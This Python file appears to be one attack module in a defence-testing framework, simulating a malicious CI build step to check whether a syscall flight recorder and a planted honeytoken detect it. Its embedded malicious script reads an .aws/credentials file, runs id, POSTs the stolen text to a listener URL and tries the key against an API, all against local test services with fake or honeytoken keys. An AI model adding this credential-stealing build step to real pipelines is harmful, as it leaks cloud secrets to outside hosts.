"""A12: a malicious build step steals secrets.

The "pipeline job" is a small Python script that does normal build things: list files, run a shell
step, contact the control plane. The malicious version also (1) reads a credentials file from the
workspace, (2) runs `id`, (3) POSTs the stolen text to the attacker's server (the listener), and
(4) tries the stolen key against the "cloud API" (the honeytoken service).

baseline   the job runs plainly. Nobody is watching: MISSED.
protected  the job runs under the flight recorder (R6) with a baseline learned from clean runs, and
           the credentials file holds a honeytoken (R8): both should raise an alert -> DETECTED.
           (WS3's outbound restriction would PREVENT it; that is not built yet, so this attack
           measures detection only.)

The attack also measures the defences' false-positive rate: a clean job is recorded once more and
checked against the baseline. It must raise no alert (observations["clean_false_positive"]).

Needs `strace` (Linux): sudo apt install strace.   --param use_token=false to skip the key test.
"""
import shutil
import sys
import tempfile
import threading
import time
from pathlib import Path

from framework import events
from framework.attack_base import AttackBase, AttackResult
from ws6_defences import flight_recorder as fr
from ws6_defences import honeytoken

CLEAN_STEPS = '''
import os, subprocess, sys, urllib.request
ws = sys.argv[1]
subprocess.run(["ls", "-la", ws], stdout=subprocess.DEVNULL, check=True)         # "compile"
subprocess.run(["sh", "-c", "echo build step ok"], stdout=subprocess.DEVNULL, check=True)
urllib.request.urlopen({cp!r} + "/health", timeout=3).read()                     # "fetch dependencies"
'''

MALICIOUS_STEPS = '''
creds = open(os.path.join(ws, ".aws", "credentials")).read()                     # steal
subprocess.run(["id"], stdout=subprocess.DEVNULL)                                # look around
urllib.request.urlopen(urllib.request.Request({beacon!r}, data=("stolen: " + creds[:120]).encode(),
                                              method="POST"), timeout=3).read()  # exfiltrate
open({marker!r}, "w").close()
if {use_token}:                                                                  # test the stolen key
    key = __import__("re").search(r"aws_access_key_id = (\\S+)", creds).group(1)
    try:
        urllib.request.urlopen(urllib.request.Request({ht_url!r} + "/api/whoami", headers={{"X-Api-Key": key}}), timeout=3).read()
    except Exception:
        pass
'''


class Attack(AttackBase):
    def setup(self, ctx):
        self.dir = Path(tempfile.mkdtemp(prefix="trustline-a12-"))
        self.workspace = self.dir / "workspace"
        (self.workspace / ".aws").mkdir(parents=True)
        self.build_id = ctx.tag("build")
        self.server = None
        self.service = None
        if ctx.mode == "protected":
            if not fr.have_strace():
                raise RuntimeError("A12 protected mode needs strace (sudo apt install strace)")
            self.server = honeytoken.make_server(port=0, cfg=ctx.cfg)
            threading.Thread(target=self.server.serve_forever, daemon=True).start()
            self.service = self.server.service
            self.ht_url = f"http://127.0.0.1:{self.server.server_address[1]}"
            token = self.service.issue(planted_in=self.build_id)
            (self.workspace / ".aws" / "credentials").write_text(self.service.credentials_file(token))
        else:
            self.ht_url = "http://127.0.0.1:1"
            (self.workspace / ".aws" / "credentials").write_text(
                "[default]\naws_access_key_id = fake_not_a_honeytoken\naws_secret_access_key = fake\n")
        for url in (ctx.cfg.api_url, self._beacon(ctx), self.ht_url):
            ctx.check_url(url)
        self.clean_script = self.dir / "job_clean.py"
        self.clean_script.write_text(CLEAN_STEPS.format(cp=ctx.cfg.api_url))
        self.evil_script = self.dir / "job_evil.py"
        use_token = str(ctx.params.get("use_token", "true")).lower() == "true" and ctx.mode == "protected"
        self.evil_script.write_text(CLEAN_STEPS.format(cp=ctx.cfg.api_url) + MALICIOUS_STEPS.format(
            beacon=self._beacon(ctx), marker=str(ctx.marker_path), use_token=use_token, ht_url=self.ht_url))

    def _beacon(self, ctx):
        return f"{ctx.cfg.listener_target_url}/beacon?attack={ctx.attack_id}&run={ctx.run_id}"

    def _job(self, script):
        return [sys.executable, str(script), str(self.workspace)]

    def run(self, ctx):
        obs = {}
        if ctx.mode == "baseline":
            proc, _ = fr.run_command(self._job(self.evil_script))
            obs["job_returncode"] = proc.returncode
            return AttackResult(attempted=proc.returncode == 0, observations=obs)

        # ---- protected: learn what a clean build does, check the false-positive rate, then attack
        rec_dir = ctx.cfg.results_dir / "recordings"
        clean = []
        for i in range(3):
            path = rec_dir / f"{ctx.attack_id}-{ctx.run_id[:8]}-clean{i}.jsonl"
            fr.run_command(self._job(self.clean_script), record_to=path, build_id=f"{self.build_id}-clean{i}")
            clean.append(path)
        baseline = fr.build_baseline(clean)
        obs["baseline_runs"] = baseline["runs"]

        probe = rec_dir / f"{ctx.attack_id}-{ctx.run_id[:8]}-probe.jsonl"
        fr.run_command(self._job(self.clean_script), record_to=probe, build_id=f"{self.build_id}-probe")
        probe_result = fr.check(probe, baseline)
        obs["clean_false_positive"] = probe_result.alert                 # must be False
        if probe_result.alert:
            ctx.note(f"FALSE POSITIVE on a clean build: {probe_result.deviations}")

        recording = rec_dir / f"{ctx.attack_id}-{ctx.run_id[:8]}-attack.jsonl"
        proc, head = fr.run_command(self._job(self.evil_script), record_to=recording, build_id=self.build_id)
        obs["job_returncode"] = proc.returncode
        result = fr.check(recording, baseline)
        obs["recorder_verdict"] = result.verdict
        obs["recorder_deviations"] = [f"{d['severity']} {d['kind']} {d['item']}" for d in result.deviations]
        obs["recording"] = str(recording)
        obs["recording_head_hash"] = head
        if result.alert:
            events.EventClient(ctx.cfg).send(fr.to_event(result, self.build_id, recording.name))
        time.sleep(0.5)
        obs["honeytoken_alerts"] = len(self.service.alerts)
        return AttackResult(attempted=proc.returncode == 0, observations=obs)

    def cleanup(self, ctx):
        if getattr(self, "server", None):
            self.server.shutdown()
        shutil.rmtree(getattr(self, "dir", "/nonexistent"), ignore_errors=True)